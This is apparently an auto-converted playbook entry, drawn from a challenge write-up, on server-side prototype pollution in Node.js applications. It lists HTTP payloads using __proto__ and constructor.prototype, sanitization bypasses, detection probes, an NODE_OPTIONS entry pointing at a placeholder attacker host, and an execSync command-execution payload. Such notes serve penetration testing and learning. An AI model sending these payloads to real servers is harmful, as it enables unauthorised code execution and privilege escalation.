---
id: challenge-prototype-pollution-in-server-side-d15f07
name: prototype pollution in server side
description: If the properties is affected by our pollution, our polluted properties might be injected into the target object as follow. If our property is added into the target object as below, we can inject malicious property which leads to privilege escalation, reverse shell, so on.
category: pwn
triggers: [prototype pollution in server side, general, unknown, prototype, pollution, server, side]
tools: [burpsuite, netcat, john]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-3c947cbaeea3
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# prototype pollution in server side

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-3c947cbaeea3.json` (`TECH-2C77B62F720742C0`)
**Source validation:** `imported`

## When to use

- prototype pollution in server side
- general
- Unknown

## Steps

### 1. Investigation

If the properties is affected by our pollution, our polluted properties might be injected into the target object as follow. If our property is added into the target object as below, we can inject malicious property which leads to privilege escalation, reverse shell, so on. Documented artifact: POST /user/update HTTP/1.1 Host: example.com ... { "name": "john", "email": "john@example.com", "__proto__": { "foo": "bar" } } // Other option { "name": "john", "email": "john@example.com", "constructor": { "prototype": { "foo": "bar" } } } // Bypass sanitization 1 { "name": "john", "email": "john@example.com", "__pro__proto__to__": { "foo": "bar" } } // Bypass sanitization 2 { "name": "john", "email": "john@example.com", "constconstructorructor": { "prototype": { "foo": "bar" } } }

### 2. Investigation (command 2)

If the properties is affected by our pollution, our polluted properties might be injected into the target object as follow. If our property is added into the target object as below, we can inject malicious property which leads to privilege escalation, reverse shell, so on. Documented artifact: { "name": "john", "email": "john@example.com", "isAdmin": false, "foo": "bar" }

### 3. JSON Spaces Overriding

Inject the additional property whose key contains spaces, and send request. In response, if indents is added at the json body as below, the polluted property affects the server. To check that in Burp Suite, click Raw tab in HTTP response window. Documented artifact: POST /user/update HTTP/1.1 { "name": "john", "email": "john@example.com", "__proto__": { "json spaces": 10 } }

### 4. JSON Spaces Overriding (command 2)

Inject the additional property whose key contains spaces, and send request. In response, if indents is added at the json body as below, the polluted property affects the server. To check that in Burp Suite, click Raw tab in HTTP response window. Documented artifact: { "name": "john", "email": "john@example.com", "json spaces": 10 }

### 5. Status Code Overriding

First off, cause syntax error deliberately by removing comma in the json body when sending POST request. Of course we receive the error response as json object that might contain "status" or "statusCode" like below. Now we try to update the status code to arbitrary number (400-599) and observe if the status code will be changed. We need to send correct json format at the time because we want to apply our payload. Finally we can check if our polluted property affects the server status by sending Documented artifact: POST /user/update HTTP/1.1 { "name": "john" "email": "john@example.com" }

### 6. Status Code Overriding (command 2)

First off, cause syntax error deliberately by removing comma in the json body when sending POST request. Of course we receive the error response as json object that might contain "status" or "statusCode" like below. Now we try to update the status code to arbitrary number (400-599) and observe if the status code will be changed. We need to send correct json format at the time because we want to apply our payload. Finally we can check if our polluted property affects the server status by sending Documented artifact: { "error":{ "status":500, "message":"Json parse error" } }

### 7. Status Code Overriding (command 3)

First off, cause syntax error deliberately by removing comma in the json body when sending POST request. Of course we receive the error response as json object that might contain "status" or "statusCode" like below. Now we try to update the status code to arbitrary number (400-599) and observe if the status code will be changed. We need to send correct json format at the time because we want to apply our payload. Finally we can check if our polluted property affects the server status by sending Documented artifact: POST /user/update HTTP/1.1 { "name": "john", "email": "john@example.com", "__proto__": { "status": 555 } }

### 8. Remote Code Execution (RCE)

Reference: https://book.hacktricks.xyz/pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce It may often occur in the child_process module in Node. shell: It enables us to set a specific shell such as sh, bash, in which to run commands. NODE_OPTIONS: The environment variable that defines the command-line arguments. Documented artifact: "__proto__": { "shell": "node", "NODE_OPTIONS": "--inspect=evil\"\".com" }

### 9. Overwrite Environment Variable

Below also can be achieved. env Set the value of the xyz to environment variables. require /proc/self/environ Inject environment variables from the current process as a module. Documented artifact: "constructor":{ "prototype":{ "env":{ "xyz":"require('child_process').execSync('whoami').toString()" }, "NODE_OPTIONS":"--require /proc/self/environ" } }

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
